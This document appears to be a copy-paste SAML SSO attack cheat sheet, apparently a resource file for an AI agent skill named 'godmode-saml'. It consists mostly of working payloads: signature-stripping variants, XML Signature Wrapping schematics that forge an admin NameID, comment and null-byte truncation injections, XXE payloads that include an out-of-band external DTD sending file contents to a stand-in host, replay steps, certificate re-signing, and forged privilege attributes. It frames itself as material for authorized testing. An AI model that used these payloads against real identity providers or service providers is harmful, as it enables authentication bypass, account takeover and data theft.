# SAML Attack Arsenal — `godmode-saml`

Copy-paste SAML SSO attack set for authorized testing. `SKILL.md` carries the curated subset and methodology. Forge/wrap only for test identities you control. Edit the **forged/injected** element for XSW — never the signed one.

---

## 1. Decode / encode recipes

```bash
# Redirect binding (GET param): URL-decode -> base64 -> raw inflate (windowBits=-15)
python3 - <<'PY'
import base64, zlib, urllib.parse, sys
s = urllib.parse.unquote(sys.argv[1])
print(zlib.decompress(base64.b64decode(s), -15).decode())
PY "$SAMLResponse"

# Re-encode for redirect binding: deflate(raw) -> base64 -> URL-encode
python3 - <<'PY'
import base64, zlib, urllib.parse, sys
raw = open(sys.argv[1],'rb').read()
d = zlib.compressobj(9, zlib.DEFLATED, -15)
print(urllib.parse.quote(base64.b64encode(d.compress(raw)+d.flush())))
PY edited.xml

# POST binding: base64 only
echo "$SAMLResponse" | base64 -d          # decode
base64 -w0 edited.xml                      # encode
```

In Burp use **SAML Raider** (decode/edit/re-encode inline, XSW automation, self-signed resigning) and the **SAML Raider Certificates** tab (import/clone/generate signing certs).

## 2. Signature exclusion / stripping variants

```text
# Submit each; acceptance = SP doesn't require a valid signature over what it trusts.
- Delete the entire <ds:Signature> element
- Delete only <ds:KeyInfo>
- Empty the <ds:SignatureValue></ds:SignatureValue>
- Empty <ds:DigestValue></ds:DigestValue>
- Replace <ds:Reference URI="#id"> with a non-existent URI
- Move <Signature> so it references a removed/renamed element
- Unsigned Response wrapping a signed-but-replaced Assertion (and vice-versa)
```

## 3. XML Signature Wrapping (XSW1–XSW8)

Core: signature stays valid over the ORIGINAL element; restructure so the SP's business logic reads a DIFFERENT, injected element you authored. The 8 variants differ in placement and ID matching. SAML Raider automates all; iterate until one logs you in as the injected `NameID`.

```text
# XSW1 — wrap the signed Response in a new forged Response; signature in the copy
# XSW2 — like XSW1 but signature not enveloping (detached)
# XSW3 — forged Assertion as SIBLING before the original signed Assertion
# XSW4 — forged Assertion as sibling; original moved inside the forged one
# XSW5 — signature's Reference matches the original; forged Assertion copies the ID
# XSW6 — forged Assertion inside the original's Signature/Object
# XSW7 — forged Assertion inside an <Extensions> element (empty-schema parent)
# XSW8 — forged Assertion inside the original Assertion's <Object> (for detached sigs)
```

Schematic (edit NameID/attributes in the FORGED block only):
```xml
<samlp:Response>
  <saml:Assertion ID="_forged">                 <!-- SP app logic reads THIS (unsigned) -->
    <saml:Subject><saml:NameID>admin</saml:NameID></saml:Subject>
    <saml:AttributeStatement>
      <saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
  <saml:Assertion ID="_original">               <!-- signature validates against THIS (you) -->
    <ds:Signature><ds:Reference URI="#_original"/></ds:Signature>
    <saml:Subject><saml:NameID>you</saml:NameID></saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

```text
# SAML Raider: intercept SAMLResponse -> "XSW" dropdown -> XSW1..XSW8 -> edit forged NameID -> forward.
```

## 4. XML comment / canonicalization injection (NameID truncation)

```xml
<!-- vulnerable text extractors return a different NameID than the signature covers -->
<NameID>admin<!---->@attacker.com</NameID>     <!-- may read "admin" -->
<NameID>admin<!-- -->.evil</NameID>
<NameID><!---->admin</NameID>
<NameID>admin&#x00;ignored</NameID>            <!-- null-byte truncation -->
<NameID>admin</NameID><!-- trailing --> 
<!-- nested text nodes split by comment: "adm"+"in" -> depends on getFirstChild vs concat -->
```

## 5. Parser-differential / namespace / canonicalization (ruby-saml class)

```text
# Verification parser != data-extraction parser -> verifier checks a benign signed node while the
#   app consumes an attacker-controlled node. (GitHub Security Lab 2025; PortSwigger 2025)
#   Authentication bypasses (ruby-saml):
#   CVE-2024-45409            — Response signature not properly verified (fix 1.12.3 / 1.17.0)
#   CVE-2025-25291/25292      — REXML vs Nokogiri parser differential (fix 1.12.4 / 1.18.0)
#   CVE-2025-66567            — incomplete fix for CVE-2025-25292; 1.12.4 still affected (fix 1.18.0)
#   CVE-2025-66568            — void canonicalization: libxml2 C14N returns "" on invalid input, digest
#                               computed over "" -> signature wrapping (fix 1.18.0; "The Fragile Lock")
#   Denial of service only (not a bypass):
#   CVE-2025-54572            — Base64 validated before message_max_bytesize (<= 1.18.0, fix 1.18.1)
# "The Fragile Lock" primitives (Fedotkin, 2025-12-10):
#   attribute pollution  : ID vs samlp:ID looked up by local name -> libxml2 and REXML pick different values
#   namespace confusion  : REXML treats xmlns / xml as ordinary attributes -> Signature visible to one parser only
#   void canonicalization: relative namespace URI (xmlns:ns="1") in the signed node -> C14N fails -> digest of ""
#   signature source     : any IdP-signed XML (metadata, metadata?sign=true, signed error responses, WS-Fed
#                          metadata) placed in an Extensions element; no captured login needed
#   tooling              : Burp extension github.com/d0ge/XSW (from the research)
# Test every SAML library: does it VERIFY and READ with the same parser and resolve the SAME node?
# Namespace-confusion / XML round-trip: craft a document that re-serializes differently than parsed.
```

## 6. XXE in SAML messages

```xml
<?xml version="1.0"?>
<!DOCTYPE Response [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<samlp:Response>...<saml:NameID>&xxe;</saml:NameID>...</samlp:Response>

<!-- Blind / OOB via external DTD -->
<!DOCTYPE Response [<!ENTITY % ext SYSTEM "http://oast/evil.dtd"> %ext;]>
<!-- evil.dtd: <!ENTITY % p "<!ENTITY e SYSTEM 'http://oast/?x=%file;'>"> -->
<!-- Billion-laughs / parameter-entity DoS: do NOT run against production -->
```

## 7. Replay & recipient/audience confusion

```text
# Replay: resubmit a captured valid SAMLResponse (after first use / after NotOnOrAfter).
#   Accepted -> missing one-time-use (assertion ID / InResponseTo tracking) or expiry enforcement.
# Cross-SP: an assertion minted for SP-A (its Recipient/Audience) accepted by SP-B -> missing
#   AudienceRestriction / Recipient validation -> cross-SP ATO.
# InResponseTo: IdP-initiated acceptance of a Response with a forged/absent InResponseTo.
# Destination/Recipient mismatch tolerated -> relay an assertion to a different ACS.
```

## 8. Self-signed / certificate attacks (SAML Raider)

```text
# Resign the whole message with your own cert (no IdP cert pinning on the SP):
- SAML Raider -> "Send Certificate" / clone IdP cert / generate self-signed -> re-sign -> forward.
- If accepted, the SP trusts any signer -> forge freely.
# Certificate faking / key-confusion: import a cloned cert with the IdP's subject but your key.
```

## 9. Attribute / authorization targets (edit in the forged assertion)

```xml
<saml:NameID>admin@target</saml:NameID>
<saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute>
<saml:Attribute Name="memberOf"><saml:AttributeValue>CN=Domain Admins</saml:AttributeValue></saml:Attribute>
<saml:Attribute Name="groups"><saml:AttributeValue>administrators</saml:AttributeValue></saml:Attribute>
<saml:Attribute Name="eduPersonAffiliation"><saml:AttributeValue>staff</saml:AttributeValue></saml:Attribute>
<!-- also: email, uid, isAdmin, entitlement, tenant/org identifiers -->
```
